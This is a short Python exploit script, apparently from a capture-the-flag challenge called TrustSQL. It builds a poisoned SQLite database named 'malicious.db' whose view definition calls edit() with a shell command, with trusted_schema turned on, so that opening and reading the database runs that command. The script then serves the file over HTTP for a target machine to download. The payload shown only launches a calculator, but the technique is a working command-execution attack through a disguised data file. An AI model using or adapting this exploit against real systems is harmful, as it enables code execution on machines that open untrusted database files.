#!/usr/bin/env python3
# TrustSQL：生成 malicious.db 并起 HTTP 服务，供靶机下载
import os
import sqlite3
import http.server
import socketserver
import threading

DB = 'malicious.db'
PORT = 8000

STMT = [
    "PRAGMA trusted_schema = ON;",
    "CREATE TABLE IF NOT EXISTS qwbDB_raw (users TEXT);",
    "INSERT INTO qwbDB_raw (users) VALUES ('admin');",
    # qwbDB 直接做成视图，定义里带 edit()
    "DROP VIEW IF EXISTS qwbDB;",
    "CREATE VIEW qwbDB AS SELECT edit('gnome-calculator;','gnome-calculator;') AS users;",
]


def build():
    if os.path.exists(DB):
        os.remove(DB)
    con = sqlite3.connect(DB)
    cur = con.cursor()
    for s in STMT:
        cur.execute(s)
    con.commit()
    con.close()
    print(f"[+] {DB} built, size={os.path.getsize(DB)}")


def serve():
    handler = http.server.SimpleHTTPRequestHandler
    with socketserver.TCPServer(("0.0.0.0", PORT), handler) as httpd:
        print(f"[+] serving on 0.0.0.0:{PORT}  ->  http://<ATTACK_IP>:{PORT}/{DB}")
        httpd.serve_forever()


if __name__ == '__main__':
    build()
    serve()
